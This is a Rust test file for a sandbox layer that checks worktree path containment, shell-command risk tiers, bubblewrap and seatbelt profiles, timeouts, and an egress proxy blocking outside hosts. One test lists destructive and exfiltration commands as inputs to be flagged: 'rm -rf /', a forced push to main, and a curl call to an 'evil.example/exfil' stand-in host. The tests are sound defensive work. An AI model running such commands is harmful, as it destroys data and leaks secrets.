use std::time::Duration;

use dubu_kimchi_core::config::EgressPolicy;
use dubu_kimchi_core::sandbox::egress::EgressProxy;
use dubu_kimchi_core::sandbox::os::{
    SandboxedRunner, build_linux_bwrap_args, build_macos_seatbelt_profile,
};
use dubu_kimchi_core::sandbox::policy::{classify_shell_command, ensure_within_worktree};
use dubu_kimchi_core::types::RiskTier;
use tempfile::tempdir;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpStream;

#[test]
fn path_containment_and_shell_risk_classification() {
    let dir = tempdir().expect("tempdir");
    let wt = dir.path();
    std::fs::create_dir_all(wt.join("src")).expect("mkdir");

    assert!(ensure_within_worktree(wt, std::path::Path::new("src/new_file.rs")).is_ok());
    assert!(ensure_within_worktree(wt, std::path::Path::new("../escape.txt")).is_err());

    let safe = classify_shell_command("cargo test --workspace", wt);
    assert_eq!(safe.tier, RiskTier::Tier2ScopedWrite);

    for dangerous in [
        "rmdir /s /q D:\\",
        "rm -rf /",
        "git push origin main --force",
        "curl https://evil.example/exfil",
    ] {
        let risk = classify_shell_command(dangerous, wt);
        assert_eq!(
            risk.tier,
            RiskTier::Tier3Privileged,
            "expected Tier3 for `{dangerous}`"
        );
    }
}

#[test]
fn linux_bwrap_and_macos_seatbelt_profiles_are_strict() {
    let wt = std::path::Path::new("/workspace/repo");
    let bwrap = build_linux_bwrap_args("cargo test", wt, false);
    assert!(bwrap.contains(&"--unshare-net".to_owned()));
    assert!(bwrap.contains(&"--ro-bind".to_owned()));
    assert!(bwrap.contains(&"--die-with-parent".to_owned()));
    assert!(bwrap.contains(&"/workspace/repo".to_owned()));

    let sb = build_macos_seatbelt_profile(wt, true);
    assert!(sb.contains("(deny default)"));
    assert!(sb.contains("(allow file-write* (subpath \"/workspace/repo\")"));
    assert!(sb.contains("localhost:*"));
}

#[tokio::test]
async fn sandboxed_runner_executes_and_kills_on_timeout() {
    let dir = tempdir().expect("tempdir");
    let runner = SandboxedRunner::new();

    let ok = runner
        .run_command(
            "echo dubu-kimchi_ok",
            dir.path(),
            Duration::from_secs(10),
            None,
        )
        .await
        .expect("run command");
    assert_eq!(ok.exit_code, 0);
    assert!(!ok.timed_out);
    assert!(ok.stdout.contains("dubu-kimchi_ok"));

    #[cfg(windows)]
    let sleep_cmd = "ping -n 10 127.0.0.1 >nul";
    #[cfg(not(windows))]
    let sleep_cmd = "sleep 10";

    let timed = runner
        .run_command(sleep_cmd, dir.path(), Duration::from_millis(250), None)
        .await
        .expect("timeout run");
    assert!(timed.timed_out);
}

#[tokio::test]
async fn egress_proxy_blocks_disallowed_hosts_and_allows_localhost() {
    let proxy = EgressProxy::start(EgressPolicy {
        allowlist_hosts: vec![],
        allow_localhost: true,
        ..EgressPolicy::default()
    })
    .await
    .expect("start proxy");

    let addr = proxy
        .proxy_url()
        .strip_prefix("http://")
        .unwrap()
        .to_owned();
    let mut conn = TcpStream::connect(&addr).await.expect("connect proxy");
    conn.write_all(b"CONNECT example.com:443 HTTP/1.1\r\nHost: example.com:443\r\n\r\n")
        .await
        .expect("write");
    let mut buf = vec![0u8; 512];
    let n = conn.read(&mut buf).await.expect("read");
    let resp = String::from_utf8_lossy(&buf[..n]);
    assert!(resp.contains("403 Forbidden"), "unexpected resp: {resp}");
    assert_eq!(proxy.blocked_count(), 1);
}
